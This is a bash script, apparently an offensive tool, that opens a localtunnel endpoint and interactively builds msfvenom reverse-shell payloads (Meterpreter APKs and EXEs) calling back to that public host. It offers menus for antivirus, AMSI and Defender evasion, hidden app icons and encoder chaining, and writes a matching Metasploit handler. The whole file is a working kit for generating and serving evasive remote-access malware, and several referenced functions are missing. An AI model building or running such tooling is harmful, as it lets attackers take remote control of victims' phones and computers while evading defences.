#!/bin/bash

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
NC='\033[0m'

# Configuration
LOCAL_LISTENER_PORT=4444
SUBDOMAIN_FILE=".last_subdomain"
LOG_FILE="tunnel.log"

# Function to extract subdomain from URL
extract_subdomain() {
    local url=$1
    echo "$url" | grep -o 'https://[^ ]*' | head -1 | sed 's#https://##; s#.loca.lt##; s#/##g'
}

# Function to get last used subdomain automatically
get_last_subdomain() {
    if [ -f "$SUBDOMAIN_FILE" ]; then
        LAST_SUBDOMAIN=$(cat $SUBDOMAIN_FILE | head -1)
        if [ ! -z "$LAST_SUBDOMAIN" ]; then
            echo -e "${BLUE}[*] Last used subdomain: $LAST_SUBDOMAIN${NC}"
            read -p "Reuse this subdomain? (y/n): " REUSE_SUBDOMAIN
            if [[ $REUSE_SUBDOMAIN =~ ^[Yy]$ ]]; then
                echo "$LAST_SUBDOMAIN"
                return 0
            fi
        fi
    fi
    
    read -p "Enter subdomain to use (or press enter for random): " USER_SUBDOMAIN
    if [ ! -z "$USER_SUBDOMAIN" ]; then
        echo "$USER_SUBDOMAIN"
    else
        echo "random"
    fi
}

# Function to setup localtunnel interactively
setup_interactive_localtunnel() {
    echo -e "${YELLOW}[+] Setting up localtunnel interactively...${NC}"
    
    SUBDOMAIN_TO_USE=$(get_last_subdomain)
    
    if [ "$SUBDOMAIN_TO_USE" == "random" ]; then
        echo -e "${BLUE}[*] Getting random subdomain assignment...${NC}"
        lt --port $LOCAL_LISTENER_PORT > temp_lt_url.txt 2>&1 &
        TUNNEL_PID=$!
    else
        echo -e "${GREEN}[*] Attempting to use subdomain: $SUBDOMAIN_TO_USE${NC}"
        lt --port $LOCAL_LISTENER_PORT --subdomain $SUBDOMAIN_TO_USE > temp_lt_url.txt 2>&1 &
        TUNNEL_PID=$!
    fi
    
    sleep 10
    
    if grep -q "your url is:" temp_lt_url.txt; then
        ASSIGNED_URL=$(grep -o 'your url is: https://[^ ]*' temp_lt_url.txt | head -1 | cut -d' ' -f4)
        PUBLIC_HOST=$(echo $ASSIGNED_URL | sed 's#https://##; s#/##g')
        ACTUAL_SUBDOMAIN=$(extract_subdomain "$ASSIGNED_URL")
        echo "$ACTUAL_SUBDOMAIN" > $SUBDOMAIN_FILE
        
        echo -e "${GREEN}[✓] LocalTunnel Active: https://$PUBLIC_HOST${NC}"
        echo -e "${GREEN}[✓] Subdomain: $ACTUAL_SUBDOMAIN${NC}"
    else
        echo -e "${RED}[-] Failed to establish localtunnel connection${NC}"
        cat temp_lt_url.txt
        exit 1
    fi
    
    PUBLIC_PORT="443"
    PUBLIC_IP=$PUBLIC_HOST
    echo "$(date): Assigned URL: https://$PUBLIC_HOST" >> "$LOG_FILE"
}

# Advanced encoder selection with architecture detection
select_advanced_encoders() {
    local platform=$1
    local payload=$2
    
    echo -e "${PURPLE}[+] Advanced Security Features Selection${NC}"
    echo -e "${CYAN}[?] Select encryption and obfuscation techniques:${NC}"
    
    # Detect architecture from payload
    if [[ $payload == *"x64"* ]] || [[ $payload == *"aarch64"* ]]; then
        ARCH="x64"
        echo -e "${BLUE}[*] Detected 64-bit architecture${NC}"
    else
        ARCH="x86"
        echo -e "${BLUE}[*] Detected 32-bit architecture${NC}"
    fi
    
    # Available encoders based on architecture
    if [ "$ARCH" == "x64" ]; then
        echo "1)  x64/zutto_dekiru (Advanced 64-bit encoder)"
        echo "2)  x64/xor (XOR encoding)"
        echo "3)  x64/xor_dynamic (Dynamic XOR)"
        echo "4)  x64/zutto_dekiru + x64/xor (Double encoding)"
        echo "5)  x64/avoid_utf8_tolower (Avoid UTF8 detection)"
        echo "6)  cmd/powershell_base64 (PowerShell base64)"
        echo "7)  generic/none (No encoding - for custom crypters)"
    else
        echo "1)  x86/shikata_ga_nai (Polymorphic XOR additive feedback)"
        echo "2)  x86/fnstenv_mov (FNSTENV MOV encoder)"
        echo "3)  x86/jmp_call_additive (JMP/CALL additive)"
        echo "4)  x86/alpha_mixed (Alpha2 mixed case)"
        echo "5)  x86/unicode_mixed (Unicode mixed encoder)"
        echo "6)  x86/call4_dword_xor (Call4 Dword XOR)"
        echo "7)  x86/context_cpuid (CPUID context key)"
        echo "8)  x86/countdown (Countdown encoder)"
        echo "9)  x86/nonupper (Non-upper encoder)"
        echo "10) x86/opt_sub (Optimized SUB encoder)"
        echo "11) x86/shikata_ga_nai + x86/fnstenv_mov (Double encoding)"
        echo "12) cmd/powershell_base64 (PowerShell base64)"
        echo "13) generic/none (No encoding - for custom crypters)"
    fi
    
    echo "14) Custom encoder (manual entry)"
    echo -n "Enter choice: "
    read ENCODER_CHOICE
    
    # Platform-specific additional options
    case $platform in
        "windows")
            echo -e "${CYAN}[?] Windows-specific evasion techniques:${NC}"
            echo "1)  Prepend Migrate (migrate to explorer.exe)"
            echo "2)  Prepend Sleep (add sleep before execution)"
            echo "3)  Windows Defender Bypass (common bypass patterns)"
            echo "4)  AMSI Bypass (Anti-Malware Scan Interface)"
            echo "5)  ETW Bypass (Event Tracing for Windows)"
            echo "6)  Process Hollowing (advanced injection)"
            echo "7)  Combine multiple techniques"
            echo -n "Select Windows evasion (comma-separated, or 0 for none): "
            read WINDOWS_EVASION
            ;;
        "android")
            echo -e "${CYAN}[?] Android-specific evasion techniques:${NC}"
            echo "1)  APK signing with legitimate certificate"
            echo "2)  String obfuscation"
            echo "3)  Anti-emulator checks"
            echo "4)  Root detection bypass"
            echo "5)  Hide app icon"
            echo -n "Select Android evasion (comma-separated, or 0 for none): "
            read ANDROID_EVASION
            ;;
        "macos"|"ios")
            echo -e "${CYAN}[?] macOS/iOS-specific evasion techniques:${NC}"
            echo "1)  Code signing bypass"
            echo "2)  Gatekeeper bypass"
            echo "3)  XProtect signature evasion"
            echo "4)  Sandbox escape patterns"
            echo -n "Select macOS/iOS evasion (comma-separated, or 0 for none): "
            read MACOS_EVASION
            ;;
    esac
    
    # Set encoder based on choice and architecture
    if [ "$ARCH" == "x64" ]; then
        case $ENCODER_CHOICE in
            1) ENCODER="x64/zutto_dekiru" ;;
            2) ENCODER="x64/xor" ;;
            3) ENCODER="x64/xor_dynamic" ;;
            4) ENCODER="x64/zutto_dekiru,x64/xor" ;;
            5) ENCODER="x64/avoid_utf8_tolower" ;;
            6) ENCODER="cmd/powershell_base64" ;;
            7) ENCODER="" ;;
            14) 
                read -p "Enter custom encoder: " CUSTOM_ENCODER
                ENCODER="$CUSTOM_ENCODER"
                ;;
            *) ENCODER="x64/zutto_dekiru" ;;
        esac
    else
        case $ENCODER_CHOICE in
            1) ENCODER="x86/shikata_ga_nai" ;;
            2) ENCODER="x86/fnstenv_mov" ;;
            3) ENCODER="x86/jmp_call_additive" ;;
            4) ENCODER="x86/alpha_mixed" ;;
            5) ENCODER="x86/unicode_mixed" ;;
            6) ENCODER="x86/call4_dword_xor" ;;
            7) ENCODER="x86/context_cpuid" ;;
            8) ENCODER="x86/countdown" ;;
            9) ENCODER="x86/nonupper" ;;
            10) ENCODER="x86/opt_sub" ;;
            11) ENCODER="x86/shikata_ga_nai,x86/fnstenv_mov" ;;
            12) ENCODER="cmd/powershell_base64" ;;
            13) ENCODER="" ;;
            14) 
                read -p "Enter custom encoder: " CUSTOM_ENCODER
                ENCODER="$CUSTOM_ENCODER"
                ;;
            *) ENCODER="x86/shikata_ga_nai" ;;
        esac
    fi
    
    # Iterations selection
    echo -e "${CYAN}[?] Number of encoding iterations (1-20, more=slower but more obfuscated):${NC}"
    read -p "Enter iterations (default 3): " ITERATIONS
    ITERATIONS=${ITERATIONS:-3}
    
    # Bad characters selection
    echo -e "${CYAN}[?] Bad characters to avoid (hex format, comma-separated):${NC}"
    echo -e "${YELLOW}Common bad chars: \\x00\\x0a\\x0d\\xff (null, newline, carriage return, 0xff)${NC}"
    read -p "Enter bad chars (default \\x00\\x0a\\x0d): " BAD_CHARS
    BAD_CHARS=${BAD_CHARS:-"\\x00\\x0a\\x0d"}
    
    # Additional security features
    echo -e "${PURPLE}[+] Additional Security Features${NC}"
    echo "1)  Prepend shellcode with nops (\\x90)"
    echo "2)  Use small size optimization"
    echo "3)  Enable stage encoding"
    echo "4)  Use custom template file"
    echo "5)  Add fake digital signature"
    echo "6)  All of the above"
    echo -n "Select additional features (comma-separated): "
    read ADDITIONAL_FEATURES
    
    # Save selections for later use
    SECURITY_OPTS=""
    
    # Add iterations if encoder is selected
    if [ ! -z "$ENCODER" ]; then
        SECURITY_OPTS="$SECURITY_OPTS -e $ENCODER -i $ITERATIONS"
    fi
    
    # Add bad characters
    if [ ! -z "$BAD_CHARS" ]; then
        SECURITY_OPTS="$SECURITY_OPTS -b '$BAD_CHARS'"
    fi
    
    # Process additional features
    if [[ $ADDITIONAL_FEATURES == *"1"* ]]; then
        SECURITY_OPTS="$SECURITY_OPTS -n 16"  # 16 nops
    fi
    
    if [[ $ADDITIONAL_FEATURES == *"2"* ]]; then
        SECURITY_OPTS="$SECURITY_OPTS -s 100000"  # small size
    fi
    
    if [[ $ADDITIONAL_FEATURES == *"3"* ]]; then
        STAGE_ENCODING=true
    fi
    
    if [[ $ADDITIONAL_FEATURES == *"4"* ]]; then
        read -p "Enter path to template file: " TEMPLATE_FILE
        if [ -f "$TEMPLATE_FILE" ]; then
            SECURITY_OPTS="$SECURITY_OPTS -x $TEMPLATE_FILE"
        fi
    fi
    
    if [[ $ADDITIONAL_FEATURES == *"5"* ]]; then
        echo -e "${YELLOW}[!] Fake signature feature would require external tools${NC}"
    fi
    
    if [[ $ADDITIONAL_FEATURES == *"6"* ]]; then
        SECURITY_OPTS="$SECURITY_OPTS -n 16 -s 100000"
        STAGE_ENCODING=true
    fi
    
    # Platform-specific evasion options
    case $platform in
        "windows")
            WINDOWS_OPTS=""
            if [[ $WINDOWS_EVASION == *"1"* ]]; then
                WINDOWS_OPTS="$WINDOWS_OPTS PrependMigrate=true"
            fi
            if [[ $WINDOWS_EVASION == *"2"* ]]; then
                WINDOWS_OPTS="$WINDOWS_OPTS PrependSleep=5"
            fi
            if [[ $WINDOWS_EVASION == *"3"* ]]; then
                WINDOWS_OPTS="$WINDOWS_OPTS WindowsDefenderBypass=true"
            fi
            if [[ $WINDOWS_EVASION == *"4"* ]]; then
                WINDOWS_OPTS="$WINDOWS_OPTS AMSIBypass=true"
            fi
            # Store for handler generation
            echo "$WINDOWS_OPTS" > .windows_opts.txt
            ;;
    esac
    
    echo -e "${GREEN}[✓] Security features configured${NC}"
    echo -e "${BLUE}[*] Encoder: ${ENCODER:-none}${NC}"
    echo -e "${BLUE}[*] Iterations: $ITERATIONS${NC}"
    echo -e "${BLUE}[*] Bad chars: $BAD_CHARS${NC}"
}

# Interactive platform selection
select_platform() {
    echo -e "${PURPLE}[+] Target Platform Selection${NC}"
    echo -e "${CYAN}[?] Select target platform:${NC}"
    echo "1) Android"
    echo "2) iOS/iPadOS"
    echo "3) Windows"
    echo "4) macOS"
    echo "5) Linux"
    echo -n "Enter choice [1-5]: "
    read PLATFORM_CHOICE
    
    case $PLATFORM_CHOICE in
        1) 
            PLATFORM="android"
            select_android_payload
            ;;
        2)
            PLATFORM="ios"
            select_ios_payload
            ;;
        3)
            PLATFORM="windows"
            select_windows_payload
            ;;
        4)
            PLATFORM="macos"
            select_macos_payload
            ;;
        5)
            PLATFORM="linux"
            select_linux_payload
            ;;
        *) echo -e "${RED}[-] Invalid platform choice${NC}"; return 1 ;;
    esac
    
    return 0
}

select_android_payload() {
    echo -e "${CYAN}[?] Select Android payload:${NC}"
    echo "1) android/meterpreter/reverse_tcp"
    echo "2) android/meterpreter/reverse_https"
    echo "3) android/meterpreter/reverse_http"
    echo "4) android/shell/reverse_tcp"
    echo "5) android/binder_tcp"
    echo "6) android/fakemeterpreter"
    echo "7) Custom Android payload"
    echo -n "Enter choice [1-7]: "
    read PAYLOAD_CHOICE
    
    case $PAYLOAD_CHOICE in
        1) PAYLOAD="android/meterpreter/reverse_tcp"; FORMAT="apk" ;;
        2) PAYLOAD="android/meterpreter/reverse_https"; FORMAT="apk" ;;
        3) PAYLOAD="android/meterpreter/reverse_http"; FORMAT="apk" ;;
        4) PAYLOAD="android/shell/reverse_tcp"; FORMAT="apk" ;;
        5) PAYLOAD="android/binder_tcp"; FORMAT="apk" ;;
        6) PAYLOAD="android/fakemeterpreter"; FORMAT="apk" ;;
        7) 
            read -p "Enter custom Android payload: " CUSTOM_PAYLOAD
            PAYLOAD="$CUSTOM_PAYLOAD"
            FORMAT="apk"
            ;;
        *) echo -e "${RED}[-] Invalid choice${NC}"; return 1 ;;
    esac
}

select_windows_payload() {
    echo -e "${CYAN}[?] Select Windows payload:${NC}"
    echo "1) windows/x64/meterpreter/reverse_tcp"
    echo "2) windows/x64/meterpreter/reverse_https"
    echo "3) windows/x64/meterpreter/reverse_http"
    echo "4) windows/x64/shell/reverse_tcp"
    echo "5) windows/meterpreter/reverse_tcp"
    echo "6) windows/meterpreter/reverse_https"
    echo "7) windows/exec (custom command)"
    echo "8) windows/x64/meterpreter/reverse_tcp_rc4"
    echo "9) windows/x64/meterpreter/reverse_winhttp"
    echo "10) windows/x64/meterpreter/reverse_winhttps"
    echo "11) Custom Windows payload"
    echo -n "Enter choice [1-11]: "
    read PAYLOAD_CHOICE
    
    case $PAYLOAD_CHOICE in
        1) PAYLOAD="windows/x64/meterpreter/reverse_tcp"; FORMAT="exe" ;;
        2) PAYLOAD="windows/x64/meterpreter/reverse_https"; FORMAT="exe" ;;
        3) PAYLOAD="windows/x64/meterpreter/reverse_http"; FORMAT="exe" ;;
        4) PAYLOAD="windows/x64/shell/reverse_tcp"; FORMAT="exe" ;;
        5) PAYLOAD="windows/meterpreter/reverse_tcp"; FORMAT="exe" ;;
        6) PAYLOAD="windows/meterpreter/reverse_https"; FORMAT="exe" ;;
        7) 
            PAYLOAD="windows/exec"
            FORMAT="exe"
            read -p "Enter command to execute: " CUSTOM_CMD
            ;;
        8) PAYLOAD="windows/x64/meterpreter/reverse_tcp_rc4"; FORMAT="exe" ;;
        9) PAYLOAD="windows/x64/meterpreter/reverse_winhttp"; FORMAT="exe" ;;
        10) PAYLOAD="windows/x64/meterpreter/reverse_winhttps"; FORMAT="exe" ;;
        11) 
            read -p "Enter custom Windows payload: " CUSTOM_PAYLOAD
            PAYLOAD="$CUSTOM_PAYLOAD"
            FORMAT="exe"
            ;;
        *) echo -e "${RED}[-] Invalid choice${NC}"; return 1 ;;
    esac
}

# Similar functions for iOS, macOS, Linux would follow...

# Interactive payload generation with advanced security
generate_payload_interactive() {
    echo -e "${PURPLE}[+] Advanced Payload Generation${NC}"
    
    read -p "Enter output filename (or press enter for auto-name): " OUTPUT_FILE
    if [ -z "$OUTPUT_FILE" ]; then
        OUTPUT_FILE="payload_${PLATFORM}_$(date +%Y%m%d_%H%M%S).$FORMAT"
    fi
    
    # Build msfvenom command with all security options
    MSFVENOM_CMD="msfvenom -p $PAYLOAD LHOST=$PUBLIC_HOST LPORT=443 -f $FORMAT"
    
    # Add security options
    MSFVENOM_CMD="$MSFVENOM_CMD $SECURITY_OPTS"
    
    # Add custom command for windows/exec if needed
    if [ "$PAYLOAD" == "windows/exec" ] && [ ! -z "$CUSTOM_CMD" ]; then
        MSFVENOM_CMD="$MSFVENOM_CMD CMD='$CUSTOM_CMD'"
    fi
    
    # Add output file
    MSFVENOM_CMD="$MSFVENOM_CMD -o $OUTPUT_FILE"
    
    echo -e "${GREEN}[*] Final msfvenom command:${NC}"
    echo -e "${YELLOW}$MSFVENOM_CMD${NC}"
    
    read -p "Execute this command? (y/n): " EXECUTE_CMD
    if [[ $EXECUTE_CMD =~ ^[Yy]$ ]]; then
        echo -e "${BLUE}[*] Generating payload with advanced obfuscation...${NC}"
        eval $MSFVENOM_CMD
        if [ $? -eq 0 ]; then
            echo -e "${GREEN}[✓] Payload successfully generated: $OUTPUT_FILE${NC}"
            
            # Additional post-processing based on platform
            case $PLATFORM in
                "android")
                    echo -e "${CYAN}[!] Android tips: Consider signing APK with:"
                    echo "jarsigner -verbose -sigalg SHA1withRSA -digestalg SHA1 -keystore my-key.keystore $OUTPUT_FILE alias_name"
                    echo "zipalign -v 4 $OUTPUT_FILE aligned-$OUTPUT_FILE"
                    ;;
                "windows")
                    echo -e "${CYAN}[!] Windows tips: Consider using PE crypters or binders for additional evasion"
                    ;;
            esac
            
            PAYLOAD_FILE=$OUTPUT_FILE
        else
            echo -e "${RED}[-] Payload generation failed!${NC}"
            return 1
        fi
    else
        echo -e "${YELLOW}[!] Payload generation cancelled${NC}"
        return 1
    fi
    
    return 0
}

# Enhanced handler generation with security features
generate_handler_interactive() {
    echo -e "${YELLOW}[?] Generate Metasploit handler with security features? (y/n): ${NC}"
    read GENERATE_HANDLER
    
    if [[ $GENERATE_HANDLER =~ ^[Yy]$ ]]; then
        read -p "Enter handler filename: " HANDLER_FILE
        if [ -z "$HANDLER_FILE" ]; then
            HANDLER_FILE="handler_${PLATFORM}_secure.rc"
        fi
        
        # Build handler with security options
        cat > $HANDLER_FILE << EOF
# Advanced Metasploit Handler for $PLATFORM
# Generated: $(date)
# Payload: $PAYLOAD
# Callback URL: https://$PUBLIC_HOST
# Security Features: $ENCODER (iterations: $ITERATIONS)

set PAYLOAD $PAYLOAD
set LHOST 0.0.0.0
set LPORT $LOCAL_LISTENER_PORT
set ReverseListenerBindPort $LOCAL_LISTENER_PORT
set OverrideLHOST $PUBLIC_HOST
set OverrideLPORT 443
set ExitOnSession false
EOF

        # Add stage encoding if selected
        if [ "$STAGE_ENCODING" = true ]; then
            cat >> $HANDLER_FILE << EOF
set EnableStageEncoding true
set StageEncoder $ENCODER
EOF
        fi

        # Add platform-specific options
        case $PLATFORM in
            "windows")
                if [ -f ".windows_opts.txt" ]; then
                    WINDOWS_OPTS=$(cat .windows_opts.txt)
                    echo "# Windows Evasion: $WINDOWS_OPTS" >> $HANDLER_FILE
                fi
                cat >> $HANDLER_FILE << EOF
set AutoRunScript migrate -f
set SessionCommunicationTimeout 300
set SessionExpirationTimeout 28800
EOF
                ;;
            "android")
                cat >> $HANDLER_FILE << EOF
set AutoRunScript multi_console_command -rc /path/to/android_commands.rc
EOF
                ;;
        esac

        cat >> $HANDLER_FILE << EOF

# Start handler
exploit -j
EOF
        
        echo -e "${GREEN}[✓] Advanced handler script generated: $HANDLER_FILE${NC}"
        echo -e "${BLUE}[*] To start handler: msfconsole -r $HANDLER_FILE${NC}"
        
        # Cleanup temp files
        rm -f .windows_opts.txt 2>/dev/null
    fi
}

# Main execution
echo -e "${GREEN}"
echo "╔══════════════════════════════════════════════╗"
echo "║      Advanced Security Payload Generator     ║"
echo "║         with Elite Evasion Techniques        ║"
echo "╚══════════════════════════════════════════════╝"
echo -e "${NC}"

# Check dependencies
if ! command -v lt &> /dev/null; then
    echo -e "${RED}[-] localtunnel not found. Install with: npm install -g localtunnel${NC}"
    exit 1
fi

if ! command -v msfvenom &> /dev/null; then
    echo -e "${RED}[-] msfvenom not found. Install Metasploit framework${NC}"
    exit 1
fi

# Step 1: Setup tunnel
setup_interactive_localtunnel

# Step 2: Select platform and payload
if ! select_platform; then
    exit 1
fi

# Step 3: Advanced security features
select_advanced_encoders "$PLATFORM" "$PAYLOAD"

# Step 4: Generate payload
if generate_payload_interactive; then
    # Step 5: Generate handler
    generate_handler_interactive
    
    echo -e "${GREEN}[✓] Advanced payload setup complete!${NC}"
    echo -e "${PURPLE}[*] Payload: $PAYLOAD_FILE${NC}"
    echo -e "${PURPLE}[*] Callback URL: https://$PUBLIC_HOST${NC}"
    echo -e "${PURPLE}[*] Security: $ENCODER (x$ITERATIONS)${NC}"
else
    echo -e "${RED}[-] Setup failed${NC}"
fi

# Cleanup
rm -f temp_lt_url.txt .windows_opts.txt 2>/dev/null

echo -e "${YELLOW}[!] Press Ctrl+C to stop the tunnel...${NC}"
wait $TUNNEL_PID

